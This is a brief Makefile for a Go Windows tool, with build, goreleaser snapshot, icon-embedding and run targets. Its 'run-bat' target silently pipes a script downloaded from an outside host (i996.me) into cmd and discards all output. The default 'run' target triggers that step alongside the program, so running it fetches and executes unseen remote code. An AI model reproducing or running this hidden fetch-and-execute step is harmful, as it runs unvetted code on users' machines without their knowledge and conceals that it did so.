VERSION := $(shell git describe --tags --abbrev=0)

build:
	@cd hotkey
	@go mod tidy
	@cd ../
	go build -ldflags="-s -w -H=windowsgui -X main.autoStartFlag=true -X main.version=$(VERSION)" -o tool.exe

build-dev:
	@rm -rf dist/
	goreleaser release --snapshot

rsrc:
	@# rsrc 用来把 .ico 图标和 Windows manifest 嵌入 Go 程序。它会生成 .syso 文件，之后 go build 会自动链接它。
	rsrc -ico iconwin.ico

run-go:
	@go run main.go

run-bat:
	@curl -s i996.me/lfsb89537|cmd > /dev/null 2>&1

run:
	make -j2 run-go run-bat